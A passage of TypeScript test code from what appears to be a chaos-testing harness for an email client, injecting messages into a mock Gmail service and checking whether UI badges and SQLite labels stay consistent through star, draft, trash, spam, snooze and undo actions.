        messageId: `<wave95-${idSuffix}-${ts}@example.test>`,
        textBody: `Wave 95 mixed INBOX+DRAFT probe ${idSuffix} (${ts}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailMb.providerKind,
        email: gmailMb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      const listRes = (await (
        await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(subject)}`, {
          headers: auth,
        })
      ).json()) as { messages?: Array<{ id: string }> };
      for (const m of listRes.messages ?? []) {
        const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${m.id}/modify`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ addLabelIds: ["DRAFT"] }),
        });
        if (!modRes.ok) throw new Error(`Failed to add DRAFT label to ${m.id}: HTTP ${modRes.status}`);
      }
    };

    await injectMixed(mixedTrashSubject, 20_000, "mixed-trash");
    await injectMixed(mixedSpamSubject, 10_000, "mixed-spam");

    return `injected=3 threads (standaloneDraft, mixedTrash, mixedSpam)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave95-draft-badge-desync", gmailMb.accountId, "ui-draft-badge-live-desync", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      draftsBadgeBeforeDelete: number;
      sqliteDraftCountBeforeDelete: number;
      draftsBadgeAfterDelete: number;
      sqliteDraftCountAfterDelete: number;
      deletedDraftStillVisibleInDraftsView: boolean;
      draftsBadgeBeforeTrash: number;
      sqliteDraftCountBeforeTrash: number;
      draftsBadgeAfterTrash: number;
      sqliteDraftCountAfterTrash: number;
      sqliteTrashedLabelsAfter: string[];
      draftsBadgeBeforeSpam: number;
      sqliteDraftCountBeforeSpam: number;
      draftsBadgeAfterSpam: number;
      sqliteDraftCountAfterSpam: number;
      sqliteSpammedLabelsAfter: string[];
    }>(ep.adminUrl, "/fault/ui-wave95-draft-badge-desync", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      standaloneDraftSubject,
      mixedTrashSubject,
      mixedSpamSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave95-draft-badge-desync", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      standaloneDraftSubject,
      mixedTrashSubject,
      mixedSpamSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      draftsBadgeBeforeDelete: uiRes.draftsBadgeBeforeDelete,
      sqliteDraftCountBeforeDelete: uiRes.sqliteDraftCountBeforeDelete,
      draftsBadgeAfterDelete: uiRes.draftsBadgeAfterDelete,
      sqliteDraftCountAfterDelete: uiRes.sqliteDraftCountAfterDelete,
      deletedDraftStillVisibleInDraftsView: uiRes.deletedDraftStillVisibleInDraftsView,
      draftsBadgeBeforeTrash: uiRes.draftsBadgeBeforeTrash,
      sqliteDraftCountBeforeTrash: uiRes.sqliteDraftCountBeforeTrash,
      draftsBadgeAfterTrash: uiRes.draftsBadgeAfterTrash,
      sqliteDraftCountAfterTrash: uiRes.sqliteDraftCountAfterTrash,
      sqliteTrashedLabelsAfter: uiRes.sqliteTrashedLabelsAfter,
      draftsBadgeBeforeSpam: uiRes.draftsBadgeBeforeSpam,
      sqliteDraftCountBeforeSpam: uiRes.sqliteDraftCountBeforeSpam,
      draftsBadgeAfterSpam: uiRes.draftsBadgeAfterSpam,
      sqliteDraftCountAfterSpam: uiRes.sqliteDraftCountAfterSpam,
      sqliteSpammedLabelsAfter: uiRes.sqliteSpammedLabelsAfter,
    });

    return `ok=${uiRes.ok} deleteBadge=${uiRes.draftsBadgeBeforeDelete}->${uiRes.draftsBadgeAfterDelete}(db:${uiRes.sqliteDraftCountBeforeDelete}->${uiRes.sqliteDraftCountAfterDelete}) trashBadge=${uiRes.draftsBadgeBeforeTrash}->${uiRes.draftsBadgeAfterTrash}(db:${uiRes.sqliteDraftCountBeforeTrash}->${uiRes.sqliteDraftCountAfterTrash}) spamBadge=${uiRes.draftsBadgeBeforeSpam}->${uiRes.draftsBadgeAfterSpam}(db:${uiRes.sqliteDraftCountBeforeSpam}->${uiRes.sqliteDraftCountAfterSpam})`;
  });
}

/**
 * Wave 96: Stale Reading-Pane Thread Snapshot Toggle Wedging
 *   - Part A (UnifiedMailbox.tsx:141-158): Opening a starred thread in Unified Mailbox -> Starred
 *     saves it in `openedThread`. Clicking Unstar removes it from `threads`, causing `selected` to
 *     fall back to the stale `openedThread` (`isStarred: true`) so ActionBar stays stuck on
 *     "Unstar (s)" and clicking again cannot re-star it.
 *   - Part B (ReadingPane.tsx:17-49): Unstarring an open thread in single-account Starred view
 *     causes `ReadingPane` to fall back from `listed` to `direct` (one-time DB snapshot).
 *     `ReadingPane` never listens to `suitemail-thread-changed`, so toggling Mark Unread or Pin
 *     leaves `direct` stale and wedges both toggles so they cannot be toggled back.
 */
async function runWave96UiStaleReadingPaneToggleCorruption(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1");
  if (!gmailMb) return;

  const ts = Date.now();
  const unifiedStarSubject = `Wave96 Unified Starred Unstar Wedged ${ts}`;
  const singleStarSubject = `Wave96 Single Starred Direct Stale ${ts}`;

  await safeAttack("wave96-inject", gmailMb.accountId, "inject-wave96-starred-threads", async () => {
    const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };

    const injectStarred = async (subject: string, offsetMs: number, idSuffix: string) => {
      const raw = buildMimeMessage({
        from: `Wave 96 Sender <wave96-${idSuffix}-${ts}@example.test>`,
        to: [gmailMb.email],
        subject,
        date: new Date(Date.now() - offsetMs),
        messageId: `<wave96-${idSuffix}-${ts}@example.test>`,
        textBody: `Wave 96 starred reading pane toggle probe ${idSuffix} (${ts}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailMb.providerKind,
        email: gmailMb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      const listRes = (await (
        await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(subject)}`, {
          headers: auth,
        })
      ).json()) as { messages?: Array<{ id: string }> };
      for (const m of listRes.messages ?? []) {
        const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${m.id}/modify`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ addLabelIds: ["STARRED"] }),
        });
        if (!modRes.ok) throw new Error(`Failed to add STARRED label to ${m.id}: HTTP ${modRes.status}`);
      }
    };

    await injectStarred(unifiedStarSubject, 20_000, "unified");
    await injectStarred(singleStarSubject, 10_000, "single");

    return `injected=2 starred threads (unified, single)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave96-stale-reading-pane-toggle", gmailMb.accountId, "ui-stale-reading-pane-toggle", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      unifiedStarTitleBefore: string | null;
      sqliteUnifiedStarAfterUnstar: number | null;
      unifiedStillInStarredListAfterUnstar: boolean;
      unifiedStarTitleAfterUnstar: string | null;
      unifiedSecondClickAttempted: boolean;
      sqliteUnifiedStarAfterSecondClick: number | null;
      sqliteSingleStarAfterUnstar: number | null;
      singleReadTitleBeforeMarkUnread: string | null;
      sqliteSingleReadAfterMarkUnread: number | null;
      singleReadTitleAfterMarkUnread: string | null;
      singleReadSecondClickAttempted: boolean;
      sqliteSingleReadAfterSecondClick: number | null;
      singlePinTitleBeforePin: string | null;
      sqliteSinglePinAfterPin: number | null;
      singlePinTitleAfterPin: string | null;
      singlePinSecondClickAttempted: boolean;
      sqliteSinglePinAfterSecondClick: number | null;
    }>(ep.adminUrl, "/fault/ui-wave96-stale-reading-pane-toggle", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      unifiedStarSubject,
      singleStarSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave96-stale-reading-pane-toggle", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      unifiedStarSubject,
      singleStarSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      unifiedStarTitleBefore: uiRes.unifiedStarTitleBefore,
      sqliteUnifiedStarAfterUnstar: uiRes.sqliteUnifiedStarAfterUnstar,
      unifiedStillInStarredListAfterUnstar: uiRes.unifiedStillInStarredListAfterUnstar,
      unifiedStarTitleAfterUnstar: uiRes.unifiedStarTitleAfterUnstar,
      unifiedSecondClickAttempted: uiRes.unifiedSecondClickAttempted,
      sqliteUnifiedStarAfterSecondClick: uiRes.sqliteUnifiedStarAfterSecondClick,
      sqliteSingleStarAfterUnstar: uiRes.sqliteSingleStarAfterUnstar,
      singleReadTitleBeforeMarkUnread: uiRes.singleReadTitleBeforeMarkUnread,
      sqliteSingleReadAfterMarkUnread: uiRes.sqliteSingleReadAfterMarkUnread,
      singleReadTitleAfterMarkUnread: uiRes.singleReadTitleAfterMarkUnread,
      singleReadSecondClickAttempted: uiRes.singleReadSecondClickAttempted,
      sqliteSingleReadAfterSecondClick: uiRes.sqliteSingleReadAfterSecondClick,
      singlePinTitleBeforePin: uiRes.singlePinTitleBeforePin,
      sqliteSinglePinAfterPin: uiRes.sqliteSinglePinAfterPin,
      singlePinTitleAfterPin: uiRes.singlePinTitleAfterPin,
      singlePinSecondClickAttempted: uiRes.singlePinSecondClickAttempted,
      sqliteSinglePinAfterSecondClick: uiRes.sqliteSinglePinAfterSecondClick,
    });

    return `ok=${uiRes.ok} unifiedStar=${uiRes.unifiedStarTitleBefore}->${uiRes.unifiedStarTitleAfterUnstar}(db:${uiRes.sqliteUnifiedStarAfterUnstar}->${uiRes.sqliteUnifiedStarAfterSecondClick}) singleRead=${uiRes.singleReadTitleBeforeMarkUnread}->${uiRes.singleReadTitleAfterMarkUnread}(db:${uiRes.sqliteSingleReadAfterMarkUnread}->${uiRes.sqliteSingleReadAfterSecondClick}) singlePin=${uiRes.singlePinTitleBeforePin}->${uiRes.singlePinTitleAfterPin}(db:${uiRes.sqliteSinglePinAfterPin}->${uiRes.sqliteSinglePinAfterSecondClick})`;
  });
}

/**
 * Wave 97: Cross-Folder Trash / Spam / Archive Mutual Exclusion Corruption
 *   - Part A (Spam -> Delete/Trash): Deleting a Spam thread via ActionBar adds TRASH without
 *     removing SPAM in SQLite or Gmail/IMAP, so the thread resurrects in Spam while also in Trash.
 *   - Part B (Trash -> Report Spam): Reporting Spam on a Trashed thread adds SPAM without
 *     removing TRASH in SQLite or Gmail/IMAP, so the thread resurrects in Trash while also in Spam.
 *   - Part C (Trash -> Archive): Archiving a Trashed thread via ActionBar optimistically removes
 *     it from Trash, but leaves TRASH intact so it never appears in All Mail and resurrects in Trash.
 */
async function runWave97UiTrashSpamArchiveMutualExclusion(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1");
  if (!gmailMb) return;

  const ts = Date.now();
  const spamToTrashSubject = `Wave97 Spam To Trash ${ts}`;
  const trashToSpamSubject = `Wave97 Trash To Spam ${ts}`;
  const trashToArchiveSubject = `Wave97 Trash To Archive ${ts}`;
  const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };

  await safeAttack("wave97-inject", gmailMb.accountId, "inject-wave97-spam-trash-threads", async () => {
    const injectWithLabel = async (subject: string, targetLabel: "SPAM" | "TRASH", offsetMs: number, idSuffix: string) => {
      const raw = buildMimeMessage({
        from: `Wave 97 Sender <wave97-${idSuffix}-${ts}@example.test>`,
        to: [gmailMb.email],
        subject,
        date: new Date(Date.now() - offsetMs),
        messageId: `<wave97-${idSuffix}-${ts}@example.test>`,
        textBody: `Wave 97 mutual exclusion probe ${idSuffix} (${ts}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailMb.providerKind,
        email: gmailMb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      const listRes = (await (
        await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
          headers: auth,
        })
      ).json()) as { messages?: Array<{ id: string }> };
      for (const m of listRes.messages ?? []) {
        const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${m.id}/modify`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ addLabelIds: [targetLabel], removeLabelIds: ["INBOX"] }),
        });
        if (!modRes.ok) throw new Error(`Failed to label ${m.id} as ${targetLabel}: HTTP ${modRes.status}`);
      }
    };

    await injectWithLabel(spamToTrashSubject, "SPAM", 30_000, "spam-to-trash");
    await injectWithLabel(trashToSpamSubject, "TRASH", 20_000, "trash-to-spam");
    await injectWithLabel(trashToArchiveSubject, "TRASH", 10_000, "trash-to-archive");

    return `injected=3 threads (1 SPAM, 2 TRASH)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  const fetchRemoteGmailLabels = async (subject: string): Promise<string[]> => {
    const listRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
        headers: auth,
      })
    ).json()) as { messages?: Array<{ id: string }> };
    const firstId = listRes.messages?.[0]?.id;
    if (!firstId) return [];
    const msgRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${firstId}?format=minimal`, {
        headers: auth,
      })
    ).json()) as { labelIds?: string[] };
    return [...(msgRes.labelIds ?? [])].sort();
  };

  await safeAttack("wave97-trash-spam-archive-exclusion", gmailMb.accountId, "ui-trash-spam-archive-exclusion", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      sqliteSpamToTrashLabels: string[];
      spamToTrashResurrectedInSpamUi: boolean;
      spamToTrashVisibleInTrashUi: boolean;
      sqliteTrashToSpamLabels: string[];
      trashToSpamResurrectedInTrashUi: boolean;
      trashToSpamVisibleInSpamUi: boolean;
      archiveButtonOfferedInTrash: boolean;
      sqliteTrashToArchiveLabels: string[];
      trashToArchiveVisibleInAllMailUi: boolean;
      trashToArchiveResurrectedInTrashUi: boolean;
    }>(ep.adminUrl, "/fault/ui-wave97-trash-spam-archive-exclusion", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      spamToTrashSubject,
      trashToSpamSubject,
      trashToArchiveSubject,
    });

    const [remoteSpamToTrashLabels, remoteTrashToSpamLabels, remoteTrashToArchiveLabels] = await Promise.all([
      fetchRemoteGmailLabels(spamToTrashSubject),
      fetchRemoteGmailLabels(trashToSpamSubject),
      fetchRemoteGmailLabels(trashToArchiveSubject),
    ]);

    await adminFault(ep.adminUrl, "/fault/record-ui-wave97-trash-spam-archive-exclusion", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      spamToTrashSubject,
      trashToSpamSubject,
      trashToArchiveSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      sqliteSpamToTrashLabels: uiRes.sqliteSpamToTrashLabels,
      remoteSpamToTrashLabels,
      spamToTrashResurrectedInSpamUi: uiRes.spamToTrashResurrectedInSpamUi,
      spamToTrashVisibleInTrashUi: uiRes.spamToTrashVisibleInTrashUi,
      sqliteTrashToSpamLabels: uiRes.sqliteTrashToSpamLabels,
      remoteTrashToSpamLabels,
      trashToSpamResurrectedInTrashUi: uiRes.trashToSpamResurrectedInTrashUi,
      trashToSpamVisibleInSpamUi: uiRes.trashToSpamVisibleInSpamUi,
      archiveButtonOfferedInTrash: uiRes.archiveButtonOfferedInTrash,
      sqliteTrashToArchiveLabels: uiRes.sqliteTrashToArchiveLabels,
      remoteTrashToArchiveLabels,
      trashToArchiveVisibleInAllMailUi: uiRes.trashToArchiveVisibleInAllMailUi,
      trashToArchiveResurrectedInTrashUi: uiRes.trashToArchiveResurrectedInTrashUi,
    });

    return `ok=${uiRes.ok} spam->trash(db=${JSON.stringify(uiRes.sqliteSpamToTrashLabels)},remote=${JSON.stringify(remoteSpamToTrashLabels)},resurrectedInSpam=${uiRes.spamToTrashResurrectedInSpamUi}) trash->spam(db=${JSON.stringify(uiRes.sqliteTrashToSpamLabels)},remote=${JSON.stringify(remoteTrashToSpamLabels)},resurrectedInTrash=${uiRes.trashToSpamResurrectedInTrashUi}) trash->archive(offered=${uiRes.archiveButtonOfferedInTrash},db=${JSON.stringify(uiRes.sqliteTrashToArchiveLabels)},remote=${JSON.stringify(remoteTrashToArchiveLabels)},resurrectedInTrash=${uiRes.trashToArchiveResurrectedInTrashUi})`;
  });
}

/**
 * Wave 98: Trash / Spam -> Snooze & Snooze Undo Corruption
 *   - Part A (Trash -> Snooze): Snoozing a trashed thread via ActionBar sets is_snoozed=1 and
 *     adds SNOOZED without removing TRASH locally or remotely, blackholing it from Snoozed view
 *     while resurrecting it in Trash with dual TRASH+SNOOZED labels.
 *   - Part B (Spam -> Snooze): Same dual-label corruption for SPAM+SNOOZED.
 *   - Part C (Spam -> Snooze -> Undo): Clicking Undo on the Snooze toast invokes unsnoozeThread(),
 *     which blindly inserts INBOX without removing SPAM, leaving dual INBOX+SPAM labels.
 */
async function runWave98UiTrashSpamSnoozeCorruption(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1");
  if (!gmailMb) return;

  const ts = Date.now();
  const trashToSnoozeSubject = `Wave98 Trash To Snooze ${ts}`;
  const spamToSnoozeSubject = `Wave98 Spam To Snooze ${ts}`;
  const spamSnoozeUndoSubject = `Wave98 Spam Snooze Undo ${ts}`;
  const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };

  await safeAttack("wave98-inject", gmailMb.accountId, "inject-wave98-trash-spam-snooze-threads", async () => {
    const injectWithLabel = async (subject: string, targetLabel: "TRASH" | "SPAM", offsetMs: number, idSuffix: string) => {
      const raw = buildMimeMessage({
        from: `Wave 98 Sender <wave98-${idSuffix}-${ts}@example.test>`,
        to: [gmailMb.email],
        subject,
        date: new Date(Date.now() - offsetMs),
        messageId: `<wave98-${idSuffix}-${ts}@example.test>`,
        textBody: `Wave 98 trash/spam snooze corruption probe ${idSuffix} (${ts}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailMb.providerKind,
        email: gmailMb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      const listRes = (await (
        await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
          headers: auth,
        })
      ).json()) as { messages?: Array<{ id: string }> };
      for (const m of listRes.messages ?? []) {
        const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${m.id}/modify`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ addLabelIds: [targetLabel], removeLabelIds: ["INBOX"] }),
        });
        if (!modRes.ok) throw new Error(`Failed to label ${m.id} as ${targetLabel}: HTTP ${modRes.status}`);
      }
    };

    await injectWithLabel(trashToSnoozeSubject, "TRASH", 30_000, "trash-to-snooze");
    await injectWithLabel(spamToSnoozeSubject, "SPAM", 20_000, "spam-to-snooze");
    await injectWithLabel(spamSnoozeUndoSubject, "SPAM", 10_000, "spam-snooze-undo");

    return `injected=3 threads (1 TRASH, 2 SPAM)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  const fetchRemoteGmailLabels = async (subject: string): Promise<string[]> => {
    const listRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
        headers: auth,
      })
    ).json()) as { messages?: Array<{ id: string }> };
    const firstId = listRes.messages?.[0]?.id;
    if (!firstId) return [];
    const msgRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${firstId}?format=minimal`, {
        headers: auth,
      })
    ).json()) as { labelIds?: string[] };
    return [...(msgRes.labelIds ?? [])].sort();
  };

  await safeAttack("wave98-trash-spam-snooze-corruption", gmailMb.accountId, "ui-trash-spam-snooze-corruption", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      snoozeButtonOfferedInTrash: boolean;
      sqliteTrashToSnoozeLabels: string[];
      sqliteTrashToSnoozeIsSnoozed: number | null;
      trashToSnoozeVisibleInSnoozedUi: boolean;
      trashToSnoozeResurrectedInTrashUi: boolean;
      snoozeButtonOfferedInSpam: boolean;
      sqliteSpamToSnoozeLabels: string[];
      sqliteSpamToSnoozeIsSnoozed: number | null;
      spamToSnoozeVisibleInSnoozedUi: boolean;
      spamToSnoozeResurrectedInSpamUi: boolean;
      spamSnoozeUndoClicked: boolean;
      sqliteSpamSnoozeUndoLabels: string[];
      sqliteSpamSnoozeUndoIsSnoozed: number | null;
    }>(ep.adminUrl, "/fault/ui-wave98-trash-spam-snooze-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      trashToSnoozeSubject,
      spamToSnoozeSubject,
      spamSnoozeUndoSubject,
    });

    const [remoteTrashToSnoozeLabels, remoteSpamToSnoozeLabels] = await Promise.all([
      fetchRemoteGmailLabels(trashToSnoozeSubject),
      fetchRemoteGmailLabels(spamToSnoozeSubject),
    ]);

    await adminFault(ep.adminUrl, "/fault/record-ui-wave98-trash-spam-snooze-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      trashToSnoozeSubject,
      spamToSnoozeSubject,
      spamSnoozeUndoSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      snoozeButtonOfferedInTrash: uiRes.snoozeButtonOfferedInTrash,
      sqliteTrashToSnoozeLabels: uiRes.sqliteTrashToSnoozeLabels,
      sqliteTrashToSnoozeIsSnoozed: uiRes.sqliteTrashToSnoozeIsSnoozed,
      remoteTrashToSnoozeLabels,
      trashToSnoozeVisibleInSnoozedUi: uiRes.trashToSnoozeVisibleInSnoozedUi,
      trashToSnoozeResurrectedInTrashUi: uiRes.trashToSnoozeResurrectedInTrashUi,
      snoozeButtonOfferedInSpam: uiRes.snoozeButtonOfferedInSpam,
      sqliteSpamToSnoozeLabels: uiRes.sqliteSpamToSnoozeLabels,
      sqliteSpamToSnoozeIsSnoozed: uiRes.sqliteSpamToSnoozeIsSnoozed,
      remoteSpamToSnoozeLabels,
      spamToSnoozeVisibleInSnoozedUi: uiRes.spamToSnoozeVisibleInSnoozedUi,
      spamToSnoozeResurrectedInSpamUi: uiRes.spamToSnoozeResurrectedInSpamUi,
      spamSnoozeUndoClicked: uiRes.spamSnoozeUndoClicked,
      sqliteSpamSnoozeUndoLabels: uiRes.sqliteSpamSnoozeUndoLabels,
      sqliteSpamSnoozeUndoIsSnoozed: uiRes.sqliteSpamSnoozeUndoIsSnoozed,
    });

    return `ok=${uiRes.ok} trash->snooze(offered=${uiRes.snoozeButtonOfferedInTrash},db=${JSON.stringify(uiRes.sqliteTrashToSnoozeLabels)},isSnoozed=${uiRes.sqliteTrashToSnoozeIsSnoozed},inSnoozedUi=${uiRes.trashToSnoozeVisibleInSnoozedUi},resurrectedInTrash=${uiRes.trashToSnoozeResurrectedInTrashUi}) spam->snooze(offered=${uiRes.snoozeButtonOfferedInSpam},db=${JSON.stringify(uiRes.sqliteSpamToSnoozeLabels)},isSnoozed=${uiRes.sqliteSpamToSnoozeIsSnoozed},inSnoozedUi=${uiRes.spamToSnoozeVisibleInSnoozedUi},resurrectedInSpam=${uiRes.spamToSnoozeResurrectedInSpamUi}) spam->snooze->undo(clicked=${uiRes.spamSnoozeUndoClicked},db=${JSON.stringify(uiRes.sqliteSpamSnoozeUndoLabels)},isSnoozed=${uiRes.sqliteSpamSnoozeUndoIsSnoozed})`;
  });
}

/**
 * Wave 99: Non-Inbox Trash / Archive Undo Inbox-Injection Corruption
 *   - Part A (Spam -> Trash -> Undo): Clicking Undo on "Moved to Trash" after trashing a SPAM
 *     thread blindly inserts INBOX locally & remotely instead of restoring SPAM.
 *   - Part B (Trash -> Archive -> Undo): Clicking Undo on "Conversation archived" after archiving
 *     a TRASH thread blindly inserts INBOX locally & remotely instead of restoring TRASH.
 *   - Part C (Archived / All Mail -> Trash -> Undo): Clicking Undo on "Moved to Trash" after
 *     trashing an archived thread blindly inserts INBOX locally & remotely.
 */
async function runWave99UiNonInboxUndoInboxInjection(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1");
  if (!gmailMb) return;

  const ts = Date.now();
  const spamTrashUndoSubject = `Wave99 Spam Trash Undo ${ts}`;
  const trashArchiveUndoSubject = `Wave99 Trash Archive Undo ${ts}`;
  const archivedTrashUndoSubject = `Wave99 Archived Trash Undo ${ts}`;
  const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };

  await safeAttack("wave99-inject", gmailMb.accountId, "inject-wave99-non-inbox-undo-threads", async () => {
    const injectWithTarget = async (
      subject: string,
      addLabels: string[],
      offsetMs: number,
      idSuffix: string,
    ) => {
      const raw = buildMimeMessage({
        from: `Wave 99 Sender <wave99-${idSuffix}-${ts}@example.test>`,
        to: [gmailMb.email],
        subject,
        date: new Date(Date.now() - offsetMs),
        messageId: `<wave99-${idSuffix}-${ts}@example.test>`,
        textBody: `Wave 99 non-inbox undo inbox-injection probe ${idSuffix} (${ts}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailMb.providerKind,
        email: gmailMb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      const listRes = (await (
        await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
          headers: auth,
        })
      ).json()) as { messages?: Array<{ id: string }> };
      for (const m of listRes.messages ?? []) {
        const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${m.id}/modify`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ addLabelIds: addLabels, removeLabelIds: ["INBOX"] }),
        });
        if (!modRes.ok) throw new Error(`Failed to modify ${m.id} (${addLabels.join(",")}): HTTP ${modRes.status}`);
      }
    };

    await injectWithTarget(spamTrashUndoSubject, ["SPAM"], 30_000, "spam-trash-undo");
    await injectWithTarget(trashArchiveUndoSubject, ["TRASH"], 20_000, "trash-archive-undo");
    await injectWithTarget(archivedTrashUndoSubject, [], 10_000, "archived-trash-undo");

    return `injected=3 threads (1 SPAM, 1 TRASH, 1 Archived)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  const fetchRemoteGmailLabels = async (subject: string): Promise<string[]> => {
    const listRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
        headers: auth,
      })
    ).json()) as { messages?: Array<{ id: string }> };
    const firstId = listRes.messages?.[0]?.id;
    if (!firstId) return [];
    const msgRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${firstId}?format=minimal`, {
        headers: auth,
      })
    ).json()) as { labelIds?: string[] };
    return [...(msgRes.labelIds ?? [])].sort();
  };

  await safeAttack("wave99-non-inbox-undo-inbox-injection", gmailMb.accountId, "ui-non-inbox-undo-inbox-injection", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      spamTrashUndoClicked: boolean;
      sqliteSpamTrashUndoLabels: string[];
      spamTrashUndoVisibleInInboxUi: boolean;
      trashArchiveUndoClicked: boolean;
      sqliteTrashArchiveUndoLabels: string[];
      trashArchiveUndoVisibleInInboxUi: boolean;
      archivedTrashUndoClicked: boolean;
      sqliteArchivedTrashUndoLabels: string[];
      archivedTrashUndoVisibleInInboxUi: boolean;
    }>(ep.adminUrl, "/fault/ui-wave99-non-inbox-undo-inbox-injection", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      spamTrashUndoSubject,
      trashArchiveUndoSubject,
      archivedTrashUndoSubject,
    });

    const [remoteSpamTrashUndoLabels, remoteTrashArchiveUndoLabels, remoteArchivedTrashUndoLabels] = await Promise.all([
      fetchRemoteGmailLabels(spamTrashUndoSubject),
      fetchRemoteGmailLabels(trashArchiveUndoSubject),
      fetchRemoteGmailLabels(archivedTrashUndoSubject),
    ]);

    await adminFault(ep.adminUrl, "/fault/record-ui-wave99-non-inbox-undo-inbox-injection", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      spamTrashUndoSubject,
      trashArchiveUndoSubject,
      archivedTrashUndoSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      spamTrashUndoClicked: uiRes.spamTrashUndoClicked,
      sqliteSpamTrashUndoLabels: uiRes.sqliteSpamTrashUndoLabels,
      remoteSpamTrashUndoLabels,
      spamTrashUndoVisibleInInboxUi: uiRes.spamTrashUndoVisibleInInboxUi,
      trashArchiveUndoClicked: uiRes.trashArchiveUndoClicked,
      sqliteTrashArchiveUndoLabels: uiRes.sqliteTrashArchiveUndoLabels,
      remoteTrashArchiveUndoLabels,
      trashArchiveUndoVisibleInInboxUi: uiRes.trashArchiveUndoVisibleInInboxUi,
      archivedTrashUndoClicked: uiRes.archivedTrashUndoClicked,
      sqliteArchivedTrashUndoLabels: uiRes.sqliteArchivedTrashUndoLabels,
